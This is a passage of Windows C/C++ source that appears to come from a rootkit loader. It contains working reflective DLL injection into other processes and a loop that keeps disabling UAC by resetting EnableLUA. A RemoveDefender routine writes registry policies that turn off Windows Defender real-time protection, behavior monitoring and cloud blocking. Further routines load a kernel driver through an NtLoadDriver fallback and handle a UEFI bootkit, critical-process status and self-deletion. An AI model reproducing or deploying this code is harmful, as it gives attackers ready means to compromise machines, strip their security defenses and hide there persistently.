    status = RegDeleteTreeW(HKEY_LOCAL_MACHINE, targetPath);
    if (status == ERROR_SUCCESS)
    {
        return TRUE;
    }

    // -------------------------------------------------------------------------
    // FALLBACK 2: WINDOWS SHELL SHIFT ENGINE (SHDeleteKeyW)
    // -------------------------------------------------------------------------
    // If the modern tree deletion was blocked or restricted by system configurations,
    // invoke the shell API parser to crawl and shred the folder key structures.
    status = SHDeleteKeyW(HKEY_LOCAL_MACHINE, targetPath);
    if (status == ERROR_SUCCESS)
    {
        return TRUE;
    }

    // -------------------------------------------------------------------------
    // FALLBACK 3: LOW-LEVEL MANUAL RECURSIVE ENGINE
    // -------------------------------------------------------------------------
    // Ultimate programmatic fallback. If higher-level APIs fail, we manually open 
    // the HKLM\SOFTWARE hive, loop through the child keys from bottom to top, 
    // strip the values out individually, and delete each node manually.
    return ManualRegistryDeleteRecursive(HKEY_LOCAL_MACHINE, targetPath);
}
BOOL Uninstall() {
	LogW(L"0x07");
    DetachAllInjectedProcesses();
	Sleep(2000);
    SetupSubscription(L"explorer.exe", L"C:\\Windows\\winnt32.exe", FALSE);
    SetCriticalProcess(FALSE);
    remove();
	DeleteConfigRegistryTreeRobust();
    if (BootkitInstalled == TRUE) {
        UninstallBootkit();
    }
    else {
        if (CheckEfiFileExists(
            L"\\EFI\\Microsoft\\Boot\\bootmgfw_orig.efi"))
        {
            UninstallBootkit();
            // Success
        }
    }
    RemoveDriverService();
	Sleep(1000);
	CompleteSelfDelete();


    return TRUE;
}

#define CHECK_INTERVAL_MS 5000

DWORD WINAPI MonitorEnableLUA(LPVOID lpParam)
{
    const wchar_t* subKey =
        L"Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System";

    while (1)
    {
        HKEY hKey = NULL;
        DWORD dwVal = 0;
        DWORD dwSize = sizeof(dwVal);
        DWORD dwType = 0;

        LONG result = RegOpenKeyExW(
            HKEY_LOCAL_MACHINE,
            subKey,
            0,
            KEY_QUERY_VALUE | KEY_SET_VALUE,
            &hKey
        );

        if (result == ERROR_SUCCESS)
        {
            result = RegQueryValueExW(
                hKey,
                L"EnableLUA",
                NULL,
                &dwType,
                (LPBYTE)&dwVal,
                &dwSize
            );

            if (result == ERROR_SUCCESS && dwType == REG_DWORD)
            {
                if (dwVal == 1)
                {
                    DWORD enableLUA = 0;

                    RegSetValueExW(
                        hKey,
                        L"EnableLUA",
                        0,
                        REG_DWORD,
                        (const BYTE*)&enableLUA,
                        sizeof(enableLUA)
                    );
					//EnableShutdownPrivilege();
     //               ExitWindowsEx(EWX_REBOOT | EWX_FORCEIFHUNG | EWX_FORCE, SHTDN_REASON_MAJOR_OPERATINGSYSTEM | SHTDN_REASON_MINOR_RECONFIG | SHTDN_REASON_FLAG_PLANNED);
                }
            }

            RegCloseKey(hKey);
        }

        Sleep(CHECK_INTERVAL_MS);
    }

    return 0;
}
BOOL IsExecutable64Bit(LPBYTE image, LPBOOL is64Bit)
{
    PIMAGE_NT_HEADERS ntHeaders = (PIMAGE_NT_HEADERS)(image + ((PIMAGE_DOS_HEADER)image)->e_lfanew);

    if (ntHeaders->Signature == IMAGE_NT_SIGNATURE)
    {
        switch (ntHeaders->OptionalHeader.Magic)
        {
        case IMAGE_NT_OPTIONAL_HDR32_MAGIC:
            *is64Bit = FALSE;
            return TRUE;
        case IMAGE_NT_OPTIONAL_HDR64_MAGIC:
            *is64Bit = TRUE;
            return TRUE;
        }
    }

    return FALSE;
}
DWORD RvaToOffset(LPBYTE image, DWORD rva)
{
    PIMAGE_NT_HEADERS ntHeaders = (PIMAGE_NT_HEADERS)(image + ((PIMAGE_DOS_HEADER)image)->e_lfanew);
    PIMAGE_SECTION_HEADER sections = (PIMAGE_SECTION_HEADER)((LPBYTE)&ntHeaders->OptionalHeader + ntHeaders->FileHeader.SizeOfOptionalHeader);

    if (rva < sections[0].PointerToRawData)
    {
        return rva;
    }
    else
    {
        for (WORD i = 0; i < ntHeaders->FileHeader.NumberOfSections; i++)
        {
            if (rva >= sections[i].VirtualAddress && rva < sections[i].VirtualAddress + sections[i].SizeOfRawData)
            {
                return rva - sections[i].VirtualAddress + sections[i].PointerToRawData;
            }
        }

        return 0;
    }
}
DWORD GetExecutableFunction(LPBYTE image, LPCSTR functionName)
{
    BOOL is64Bit;
    if (IsExecutable64Bit(image, &is64Bit))
    {
        PIMAGE_EXPORT_DIRECTORY exportDirectory;
        if (is64Bit)
        {
            PIMAGE_NT_HEADERS64 ntHeaders = (PIMAGE_NT_HEADERS64)(image + ((PIMAGE_DOS_HEADER)image)->e_lfanew);
            exportDirectory = (PIMAGE_EXPORT_DIRECTORY)(image + RvaToOffset(image, ntHeaders->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress));
        }
        else
        {
            PIMAGE_NT_HEADERS32 ntHeaders = (PIMAGE_NT_HEADERS32)(image + ((PIMAGE_DOS_HEADER)image)->e_lfanew);
            exportDirectory = (PIMAGE_EXPORT_DIRECTORY)(image + RvaToOffset(image, ntHeaders->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress));
        }

        LPDWORD nameDirectory = (LPDWORD)(image + RvaToOffset(image, exportDirectory->AddressOfNames));
        LPWORD nameOrdinalDirectory = (LPWORD)(image + RvaToOffset(image, exportDirectory->AddressOfNameOrdinals));

        for (DWORD i = 0; i < exportDirectory->NumberOfNames; i++)
        {
            if (StrStrA((PCHAR)(image + RvaToOffset(image, *nameDirectory)), functionName))
            {
                return RvaToOffset(image, *(LPDWORD)(image + RvaToOffset(image, exportDirectory->AddressOfFunctions) + *nameOrdinalDirectory * sizeof(DWORD)));
            }

            nameDirectory++;
            nameOrdinalDirectory++;
        }
    }

    return 0;
}
DWORD InjectDllFileLess(DWORD dwProcessID, LPBYTE lpDllBuffer, DWORD dwDllSize)
{
    // 1. Parameter Validation
    if (dwProcessID == 0 || dwProcessID == (DWORD)-1 || lpDllBuffer == nullptr || dwDllSize == 0)
    {
        return ERROR_INVALID_PARAMETER;
    }

    // 2. Resolve the function offset inside . local buffer before allocating target memory
    // . loader logic: GetExecutableFunction(dll, "ReflectiveDllMain")
    DWORD dwEntryPointOffset = GetExecutableFunction(lpDllBuffer, "ReflectiveDllMain");

    // 3. Open target process with explicit execution and allocation rights
    const HANDLE hTargetProcess = OpenProcess(
        PROCESS_CREATE_THREAD | PROCESS_QUERY_INFORMATION | PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ,
        FALSE,
        dwProcessID
    );

    // 4. Allocate memory inside the target process for the raw PE file
    const LPVOID lpTargetBaseAddress = VirtualAllocEx(
        hTargetProcess,
        nullptr,
        dwDllSize,
        MEM_COMMIT | MEM_RESERVE,
        PAGE_EXECUTE_READWRITE
    );

    // 5. Copy the raw memory buffer directly into the target process memory space
    if (!WriteProcessMemory(hTargetProcess, lpTargetBaseAddress, lpDllBuffer, dwDllSize, nullptr))
    {
        DWORD dwError = GetLastError();
        VirtualFreeEx(hTargetProcess, lpTargetBaseAddress, 0, MEM_RELEASE);
        CloseHandle(hTargetProcess);
        return dwError;
    }

    // 6. Calculate the absolute entry point address inside the target process memory space
    // Base Allocation Address + RVA Offset of ReflectiveDllMain
    LPTHREAD_START_ROUTINE lpRemoteExecutionAddress = (LPTHREAD_START_ROUTINE)((ULONG_PTR)lpTargetBaseAddress + dwEntryPointOffset);

    // 7. Execute the Reflective Loader entry point inside the target process
    // The parameter passed is the base address of the raw DLL so the loader knows where it resides
    const HANDLE hThread = CreateRemoteThread(
        hTargetProcess,
        nullptr,
        0,
        lpRemoteExecutionAddress,
        lpTargetBaseAddress,
        0,
        nullptr
    );

    if (hThread == NULL || hThread == INVALID_HANDLE_VALUE)
    {
        DWORD dwError = GetLastError();
        VirtualFreeEx(hTargetProcess, lpTargetBaseAddress, 0, MEM_RELEASE);
        CloseHandle(hTargetProcess);
        return dwError; // Returns the exact security blocking error code
    }

    // Clean up handles cleanly after thread spun up successfully
    CloseHandle(hThread);
    CloseHandle(hTargetProcess);
    return ERROR_SUCCESS;
}
BOOL Is64BitProcess(DWORD processId, LPBOOL is64Bit)
{
    BOOL result = FALSE;

    if (Is64BitOperatingSystem())
    {
        HANDLE process = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, processId);
        if (process)
        {
            BOOL wow64;
            if (IsWow64Process(process, &wow64))
            {
                *is64Bit = wow64 ? FALSE : TRUE;
                result = TRUE;
            }

            CloseHandle(process);
        }
    }
    else
    {
        *is64Bit = FALSE;
        result = TRUE;
    }

    return result;
}
BOOL GetProcessFileName(DWORD processId, PWCHAR fileName, DWORD fileNameLength)
{
    BOOL result = FALSE;

    HANDLE process = OpenProcess(PROCESS_QUERY_INFORMATION | PROCESS_VM_READ, FALSE, processId);
    if (process)
    {
        WCHAR path[MAX_PATH + 1];
        if (GetProcessImageFileNameW(process, path, MAX_PATH))
        {
            LPWSTR resultFileName = PathFindFileNameW(path);
            if ((DWORD)lstrlenW(resultFileName) <= fileNameLength)
            {
                StrCpyW(fileName, resultFileName);
                result = TRUE;
            }
        }

        CloseHandle(process);
    }

    return result;
}
BOOL GetProcessIntegrityLevel(HANDLE process, LPDWORD integrityLevel)
{
    BOOL result = FALSE;

    HANDLE token;
    if (OpenProcessToken(process, TOKEN_QUERY, &token))
    {
        DWORD tokenSize;
        if (!GetTokenInformation(token, TokenIntegrityLevel, NULL, 0, &tokenSize) && GetLastError() == ERROR_INSUFFICIENT_BUFFER)
        {
            PTOKEN_MANDATORY_LABEL tokenMandatoryLabel = (PTOKEN_MANDATORY_LABEL)LocalAlloc(0, tokenSize);
            if (tokenMandatoryLabel)
            {
                if (GetTokenInformation(token, TokenIntegrityLevel, tokenMandatoryLabel, tokenSize, &tokenSize))
                {
                    *integrityLevel = *GetSidSubAuthority(tokenMandatoryLabel->Label.Sid, *GetSidSubAuthorityCount(tokenMandatoryLabel->Label.Sid) - 1);
                    result = TRUE;
                }

                LocalFree(tokenMandatoryLabel);
            }
        }

        CloseHandle(token);
    }

    return result;
}

BOOL InjectDllReflective(DWORD processId, LPBYTE dll, DWORD dllSize, DWORD timeout)
{
    BOOL result = FALSE;

    // The bitness of the process must match the bitness of the DLL, otherwise the process will crash.
    BOOL isProcess64Bit, isDll64Bit;
    if (Is64BitProcess(processId, &isProcess64Bit) && IsExecutable64Bit(dll, &isDll64Bit) && isProcess64Bit == isDll64Bit)
    {
        HANDLE process = OpenProcess(PROCESS_CREATE_THREAD | PROCESS_QUERY_INFORMATION | PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ, FALSE, processId);
        if (process)
        {
            // Check, if the executable name is on the exclusion list (see: PROCESS_EXCLUSIONS)
            BOOL processExcluded = FALSE;
            WCHAR processName[MAX_PATH + 1];
            if (GetProcessFileName(processId, processName, MAX_PATH))
            {
                LPCWSTR exclusions[] = PROCESS_EXCLUSIONS;
                for (ULONG i = 0; i < sizeof(exclusions) / sizeof(LPCWSTR); i++)
                {
                    if (!StrCmpIW(processName, exclusions[i]))
                    {
                        processExcluded = TRUE;
                        break;
                    }
                }
            }

            if (!processExcluded)
            {
                // Do not inject critical processes (smss, csrss, wininit, etc.).
                ULONG breakOnTermination;
                if (NT_SUCCESS(NtQueryInformationProcess(process, ProcessBreakOnTermination, &breakOnTermination, sizeof(ULONG), NULL)) && !breakOnTermination)
                {
                    // Sandboxes tend to crash when injecting shellcode. Only inject medium IL and above.
                    DWORD integrityLevel;
                    if (GetProcessIntegrityLevel(process, &integrityLevel) && integrityLevel >= SECURITY_MANDATORY_MEDIUM_RID)
                    {
                        // Get function pointer to the shellcode that loads the DLL reflectively.
                        DWORD entryPoint = GetExecutableFunction(dll, "ReflectiveDllMain");
                        if (entryPoint)
                        {
                            LPBYTE allocatedMemory = (LPBYTE)VirtualAllocEx(process, NULL, dllSize, MEM_RESERVE | MEM_COMMIT, PAGE_EXECUTE_READWRITE);
                            if (allocatedMemory)
                            {
                                if (WriteProcessMemory(process, allocatedMemory, dll, dllSize, NULL))
                                {
                                    HANDLE thread = NULL;
                                    if (NT_SUCCESS(XCX_NtCreateThreadEx(&thread, 0x1fffff, NULL, process, allocatedMemory + entryPoint, allocatedMemory, 0, 0, 0, 0, NULL)))
                                    {
                                        if (timeout > 0 && WaitForSingleObject(thread, timeout) == WAIT_OBJECT_0)
                                        {
                                            // Return TRUE, only if DllMain returned TRUE.
                                            // DllMain returns FALSE, for example, if r77 is already injected.
                                            DWORD exitCode;
                                            if (GetExitCodeThread(thread, &exitCode))
                                            {
                                                result = exitCode != 0;
                                            }
                                        }

                                        CloseHandle(thread);
                                    }
                                }
                            }
                        }
                    }
                }
            }

            CloseHandle(process);
        }
    }

    return result;
}

// Helper function to check if a process ID is still alive
BOOL IsProcessAlive(DWORD pid)
{
    if (pid == 0) return FALSE;
    HANDLE hProcess = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
    if (hProcess != NULL)
    {
        DWORD exitCode = 0;
        if (GetExitCodeProcess(hProcess, &exitCode))
        {
            CloseHandle(hProcess);
            return (exitCode == STILL_ACTIVE);
        }
        CloseHandle(hProcess);
    }
    return FALSE;
}

DWORD GetPidByName(const wchar_t* processName)
{
    DWORD pid = 0;
    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot != INVALID_HANDLE_VALUE)
    {
        PROCESSENTRY32W pe;
        pe.dwSize = sizeof(PROCESSENTRY32W);
        if (Process32FirstW(hSnapshot, &pe))
        {
            do {
                if (_wcsicmp(pe.szExeFile, processName) == 0)
                {
                    pid = pe.th32ProcessID;
                    break;
                }
            } while (Process32NextW(hSnapshot, &pe));
        }
        CloseHandle(hSnapshot);
    }
    return pid;
}

BOOL WriteRootkitHelperHeader() {
    BOOL result = FALSE;

    LPBYTE module = (LPBYTE)GetModuleHandle(NULL);
    if (module) {
        PIMAGE_DOS_HEADER dosHeader = (PIMAGE_DOS_HEADER)module;
        if (dosHeader->e_magic == IMAGE_DOS_SIGNATURE) {

            // 1. CHOOSE A SAFE OFFSET: Use an unused byte offset in the DOS header area 
            // e.g., using the e_minalloc or e_ip fields which are ignored by modern Windows loaders
            LPWORD customSignaturePtr = (LPWORD)&dosHeader->e_minalloc;

            DWORD oldProtect;
            // 2. Change permissions using a standard 4KB page size
            if (VirtualProtectEx(GetCurrentProcess(), module, 4096, PAGE_READWRITE, &oldProtect)) {

                // Write . custom signature safely without breaking the "PE\0\0" marker
                *customSignaturePtr = XCX_SERVICE_SIGNATURE;

                // Restore original memory protection states
                VirtualProtectEx(GetCurrentProcess(), module, 4096, oldProtect, &oldProtect);
                result = TRUE;
            }
        }
    }
    return result;
}

/*Deal With Defender...*/

static void CreateRegistryKey(HKEY hKeyRoot, LPCSTR subKey) {
    HKEY hKey;
    LONG lRes = RegCreateKeyExA(hKeyRoot, subKey, 0, NULL, 0, KEY_WRITE, NULL, &hKey, NULL);
    RegCloseKey(hKey);
}


static void SetRegistryMap(HKEY hKeyRoot, LPCSTR subKey, std::map<LPCSTR, DWORD> dict,
    WORD subKeyFore = FOREGROUND_INTENSITY, WORD keyValue = FOREGROUND_GREEN) {
    HKEY hKey;
    LONG lRes = RegOpenKeyExA(hKeyRoot, subKey, 0, KEY_SET_VALUE, &hKey);

    for (std::pair<LPCSTR, DWORD> p : dict)
    {
        LPCSTR key = p.first;
        DWORD data = p.second;
        lRes = RegSetValueExA(hKey, key, 0, REG_DWORD, (const BYTE*)&data, sizeof(data));
    }

    RegCloseKey(hKey);
}


BOOL RemoveDefender() {
#pragma region Maps

    std::map<LPCSTR, DWORD> winDefender = {
    { "DisableAntiSpyware", 1 },
    { "DisableRealtimeMonitoring", 1 },
    { "DisableAntiVirus", 1 },
    { "DisableSpecialRunningModes", 1 },
    { "DisableRoutinelyTakingAction", 1 },
    { "ServiceKeepAlive", 0 },
    };

    std::map<LPCSTR, DWORD> rTimeProt = {
       { "DisableBehaviorMonitoring", 1 },
       { "DisableOnAccessProtection", 1 },
       { "DisableScanOnRealtimeEnable", 1 },
       { "DisableRealtimeMonitoring", 1 },
    };

    std::map<LPCSTR, DWORD> signUpd = {
       { "ForceUpdateFromMU", 0 },
    };

    std::map<LPCSTR, DWORD> spynet = {
       { "DisableBlockAtFirstSeen", 1 },
    };

#pragma endregion
    HKEY hKey = HKEY_LOCAL_MACHINE;
    LPCSTR winDefSK = "SOFTWARE\\Policies\\Microsoft\\Windows Defender";
    SetRegistryMap(hKey, winDefSK, winDefender, 14);
    std::cout << std::endl;

    LPCSTR rTimeProtSK = "SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Real-Time Protection";
    CreateRegistryKey(hKey, rTimeProtSK);
    SetRegistryMap(hKey, rTimeProtSK, rTimeProt, 14);
    std::cout << std::endl;

    LPCSTR signUpdSK = "SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Signature Updates";
    CreateRegistryKey(hKey, signUpdSK);
    SetRegistryMap(hKey, signUpdSK, signUpd, 14);
    std::cout << std::endl;

    LPCSTR spynetSK = "SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Spynet";
    CreateRegistryKey(hKey, spynetSK);
    SetRegistryMap(hKey, spynetSK, spynet, 14);


	return TRUE;
}


bool SendControlRequest(DWORD ioctlCode, PVOID inputBuffer, DWORD inputBufferSize) {
    HANDLE hDriver = CreateFileW(DEVICE_NAME, GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);

    if (hDriver == INVALID_HANDLE_VALUE) {
        return false;
    }

    int driverStatus = 0;
    DWORD bytesReturned = 0;

    // Send request via buffered mapping
    BOOL success = DeviceIoControl(hDriver, ioctlCode, inputBuffer, inputBufferSize, &driverStatus, sizeof(driverStatus), &bytesReturned, NULL);
    CloseHandle(hDriver);

    if (!success) {
        return false;
    }

    // Driver returns its NTSTATUS / internal status into our output buffer
    if (driverStatus == 0) { // STATUS_SUCCESS
        return true;
    }
    else {
        return false;
    }
}

BOOLEAN ExtractResourceToFolder(int ResourceId, LPCWSTR TargetDirectory, LPCWSTR TargetFileName, PWCHAR OutPath)
{
    // Combine directory and filename
    PathCombineW(OutPath, TargetDirectory, TargetFileName);

    // Disable WOW64 File System Redirection to ensure we write to real System32 on x64 systems
    PVOID OldValue = NULL;
    BOOL IsWow64 = FALSE;
    IsWow64Process(GetCurrentProcess(), &IsWow64);
    if (IsWow64)
    {
        Wow64DisableWow64FsRedirection(&OldValue);
    }

    // Find and load the resource
    HRSRC hRes = FindResourceW(NULL, MAKEINTRESOURCEW(ResourceId), L"SYS");
    if (!hRes)
    {
        //if (IsWow64) Wow64RevertWow64FsRedirection(OldValue);
        return FALSE;
    }

    DWORD resSize = SizeofResource(NULL, hRes);
    HGLOBAL hResData = LoadResource(NULL, hRes);
    PVOID pResBuffer = LockResource(hResData);

    if (!pResBuffer)
    {
        //if (IsWow64) Wow64RevertWow64FsRedirection(OldValue);
        return FALSE;
    }

    // Write buffer to disk
    HANDLE hFile = CreateFileW(OutPath, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE)
    {
        //if (IsWow64) Wow64RevertWow64FsRedirection(OldValue);
        return FALSE;
    }

    DWORD bytesWritten = 0;
    BOOL result = WriteFile(hFile, pResBuffer, resSize, &bytesWritten, NULL);
    CloseHandle(hFile);

    // Re-enable WOW64 redirection if it was disabled
    //if (IsWow64)
    //{
    //    Wow64RevertWow64FsRedirection(OldValue);
    //}

    return result && (bytesWritten == resSize);
}
BOOL SetFirmwarePrivilege(BOOL bEnable) {
    HANDLE hToken;
    TOKEN_PRIVILEGES tp;
    LUID luid;

    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hToken)) {
        return FALSE;
    }

    if (!LookupPrivilegeValueW(NULL, SE_SYSTEM_ENVIRONMENT_NAME, &luid)) {
        CloseHandle(hToken);
        return FALSE;
    }

    tp.PrivilegeCount = 1;
    tp.Privileges[0].Luid = luid;
    tp.Privileges[0].Attributes = bEnable ? SE_PRIVILEGE_ENABLED : 0;

    // 1. Capture the actual success boolean of the function call
    BOOL bResult = AdjustTokenPrivileges(hToken, FALSE, &tp, sizeof(TOKEN_PRIVILEGES), NULL, NULL);

    // 2. AdjustTokenPrivileges can return TRUE but still fail to assign the privilege
    // (indicated by ERROR_NOT_ALL_ASSIGNED)
    if (!bResult || GetLastError() == ERROR_NOT_ALL_ASSIGNED) {
        CloseHandle(hToken);
        return FALSE;
    }

    CloseHandle(hToken);
    return TRUE;
}
BOOL IsSecureBootEnabled()
{
    // Try to acquire privilege first
    if (!SetFirmwarePrivilege(TRUE)) {
        return FALSE;
    }

    BYTE bSecureBootState = 0;
    // Note: Do not include curly brackets around the GUID string for this API
    LPCWSTR uefiNamespaceGuid = L"{8BE4DF61-93CA-11D2-AA0D-00E098032B8C}";

    DWORD dwRet = GetFirmwareEnvironmentVariableW(
        L"SecureBoot",
        uefiNamespaceGuid,
        &bSecureBootState,
        sizeof(BYTE)
    );


    // Turn privilege off when done
    SetFirmwarePrivilege(FALSE);

    if (dwRet > 0 && bSecureBootState == 1)
    {
        return TRUE;
    }

    return FALSE;
}

BOOL IsServiceRunning(const wchar_t* serviceName)
{
    BOOL running = FALSE;

    SC_HANDLE scm = OpenSCManagerW(
        NULL,
        NULL,
        SC_MANAGER_CONNECT
    );

    if (scm == NULL)
        return FALSE;

    SC_HANDLE service = OpenServiceW(
        scm,
        serviceName,
        SERVICE_QUERY_STATUS
    );

    if (service != NULL)
    {
        SERVICE_STATUS status;

        if (QueryServiceStatus(service, &status))
        {
            running = (status.dwCurrentState == SERVICE_RUNNING);
        }

        CloseServiceHandle(service);
    }

    CloseServiceHandle(scm);

    return running;
}

DriverState CheckDriverStatus(LPCWSTR szServiceName, LPCWSTR szDeviceName, BOOL bBootkitInstalled)
{
    // 1. Structural bypass rule
    if (bBootkitInstalled == TRUE)
    {
        return DRIVER_RUNNING;
    }

    // 2. Open the Service Control Manager database
    SC_HANDLE hSCM = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_CONNECT);
    if (hSCM == nullptr)
    {
        // Fallback to basic device link check if SCM is unreachable
        HANDLE hDevice = CreateFileW(szDeviceName, GENERIC_READ, 0, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
        if (hDevice != INVALID_HANDLE_VALUE) {
            CloseHandle(hDevice);
            return DRIVER_RUNNING;
        }
        return DRIVER_NOT_EXIST;
    }

    DriverState finalState = DRIVER_NOT_EXIST;

    // 3. Open the service object requesting query rights
    SC_HANDLE hService = OpenServiceW(hSCM, szServiceName, SERVICE_QUERY_STATUS);
    if (hService != nullptr)
    {
        // Service opened successfully, meaning the driver definitely exists
        finalState = DRIVER_INSTALLED_STOPPED;

        // 4. Query the real-time operational status structure
        SERVICE_STATUS_PROCESS ssStatus;
        DWORD dwBytesNeeded;
        if (QueryServiceStatusEx(hService, SC_STATUS_PROCESS_INFO, (LPBYTE)&ssStatus, sizeof(SERVICE_STATUS_PROCESS), &dwBytesNeeded))
        {
            if (ssStatus.dwCurrentState == SERVICE_RUNNING)
            {
                finalState = DRIVER_RUNNING;
            }
        }

        CloseServiceHandle(hService);
    }
    else
    {
        if (GetLastError() == ERROR_ACCESS_DENIED)
        {
            finalState = DRIVER_INSTALLED_STOPPED;
        }
    }

    CloseServiceHandle(hSCM);

    // 5. Double-check validation fallback via . raw Symlink path 
    if (finalState == DRIVER_NOT_EXIST)
    {
        HANDLE hDevice = CreateFileW(szDeviceName, GENERIC_READ, 0, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
        if (hDevice != INVALID_HANDLE_VALUE)
        {
            CloseHandle(hDevice);
            finalState = DRIVER_RUNNING;
        }
    }

    g_CurrentDriverState = finalState;
    return finalState;
}

BOOL SetDriverPrivilege(BOOL bEnable) {
    HANDLE hToken;
    TOKEN_PRIVILEGES tp;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hToken))
        return FALSE;

    if (!LookupPrivilegeValueW(NULL, L"SeLoadDriverPrivilege", &tp.Privileges[0].Luid)) {
        CloseHandle(hToken);
        return FALSE;
    }

    tp.PrivilegeCount = 1;
    tp.Privileges[0].Attributes = bEnable ? SE_PRIVILEGE_ENABLED : 0;

    BOOL result = AdjustTokenPrivileges(hToken, FALSE, &tp, sizeof(TOKEN_PRIVILEGES), NULL, NULL);
    CloseHandle(hToken);
    return result && (GetLastError() == ERROR_SUCCESS);
}

void TryStartDriverDualPath() {
    DriverLoaded = FALSE;

    // =========================================================================
    // PATH A: TRY STANDARD SERVICE CONTROL MANAGER METHOD FIRST
    // =========================================================================
    SC_HANDLE hSCM = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_CONNECT);
    if (hSCM) {
        SC_HANDLE hService = OpenServiceW(hSCM, ROOTKIT_SERVICE_NAME, SERVICE_START | SERVICE_QUERY_STATUS);
        if (hService) {
            SERVICE_STATUS_PROCESS ssp;
            DWORD bytesNeeded;

            // Check if already active
            if (QueryServiceStatusEx(hService, SC_STATUS_PROCESS_INFO, (LPBYTE)&ssp, sizeof(ssp), &bytesNeeded)) {
                if (ssp.dwCurrentState == SERVICE_RUNNING) {
                    DriverLoaded = TRUE;
                }
            }

            // Attempt launch if stopped
            if (!DriverLoaded && StartServiceW(hService, 0, nullptr)) {
                for (int i = 0; i < 12; i++) { // Poll for up to 3 seconds
                    Sleep(250);
                    if (QueryServiceStatusEx(hService, SC_STATUS_PROCESS_INFO, (LPBYTE)&ssp, sizeof(ssp), &bytesNeeded)) {
                        if (ssp.dwCurrentState == SERVICE_RUNNING) {
                            DriverLoaded = TRUE;
                            break;
                        }
                    }
                }
            }
            CloseServiceHandle(hService);
        }
        CloseServiceHandle(hSCM);
    }

    // =========================================================================
    // PATH B: FALLBACK TO NATIVE NT METHOD (Registry Config Bypass Engine)
    // =========================================================================
    // 1. Elevate process security token privileges
    if (!SetDriverPrivilege(TRUE)) {
        //MessageBoxW(NULL, L"Failed to acquire SeLoadDriverPrivilege.\nMake sure you run as Administrator.", L"Privilege Error", MB_OK | MB_ICONERROR);
        return;
    }

    // 2. Resolve NTDLL Native Entry Points
    HMODULE hNtdll = GetModuleHandleW(L"ntdll.dll");
    if (hNtdll) {
        auto NtLoadDriver = (pfnNtLoadDriver)GetProcAddress(hNtdll, "NtLoadDriver");
        auto RtlInitUnicodeString = (pfnRtlInitUnicodeString)GetProcAddress(hNtdll, "RtlInitUnicodeString");

        if (NtLoadDriver && RtlInitUnicodeString) {
            // Reconstruct the registry device entry target path mapping 
            // It must be in the format: \Registry\Machine\System\CurrentControlSet\Services\<.ServiceName>
            wchar_t ntRegPath[512];
            swprintf_s(ntRegPath, L"\\Registry\\Machine\\System\\CurrentControlSet\\Services\\%s", ROOTKIT_SERVICE_NAME);

            UNICODE_STRING ustrRegPath;
            RtlInitUnicodeString(&ustrRegPath, ntRegPath);

            // Execute raw driver allocation registration mapping
            NTSTATUS status = NtLoadDriver(&ustrRegPath);

            if (status == 0x00000000) { // STATUS_SUCCESS
                DriverLoaded = TRUE;
                //MessageBoxW(NULL, L"Driver initialized successfully via Path B (Native NT Engine).", L"Initialization Success", MB_OK | MB_ICONINFORMATION);
            }
            else if (status == 0xC000010E) { // STATUS_IMAGE_ALREADY_LOADED
                DriverLoaded = TRUE;
                //MessageBoxW(NULL, L"Driver is already mapped into memory (Native System Registry Engine).", L"Initialization Success", MB_OK | MB_ICONINFORMATION);
            }
            else {
				DriverLoaded = FALSE;
                //wchar_t errMsg[256];
                //swprintf_s(errMsg, L"Both Paths Exhausted.\nPath A: Error 1060 (No SCM Entry)\nPath B: NtLoadDriver failed (NTSTATUS: 0x%08X)", status);
                //MessageBoxW(NULL, errMsg, L"Fatal Initialization Failure", MB_OK | MB_ICONERROR);
            }
        }
    }

    // Drop tracking privileges cleanly
    SetDriverPrivilege(FALSE);
}

bool IsUserInAdminGroup(void) {
    wchar_t username[UNLEN + 1];
    DWORD username_len = UNLEN + 1;

    // 1. Dynamically get the current user's name
    if (!GetUserNameW(username, &username_len)) {
        return false;
    }

    DWORD dwLevel = 0;
    DWORD dwPrefMaxLen = MAX_PREFERRED_LENGTH;
    DWORD dwEntriesRead = 0;
    DWORD dwTotalEntries = 0;
    LPLOCALGROUP_USERS_INFO_0 pBuffer = NULL;
    NET_API_STATUS nStatus;
    bool isAdmin = false;

    // 2. Pass the retrieved username instead of NULL
    nStatus = NetUserGetLocalGroups(NULL, username, dwLevel, LG_INCLUDE_INDIRECT,
        (LPBYTE*)&pBuffer, dwPrefMaxLen,
        &dwEntriesRead, &dwTotalEntries);

    if (nStatus == NERR_Success && pBuffer != NULL) {
        for (DWORD i = 0; i < dwEntriesRead; i++) {
            if (wcscmp(pBuffer[i].lgrui0_name, L"Administrators") == 0) {
                isAdmin = true;
                break;
            }
        }
    }

    if (pBuffer != NULL) {
        NetApiBufferFree(pBuffer);
    }

    return isAdmin;
}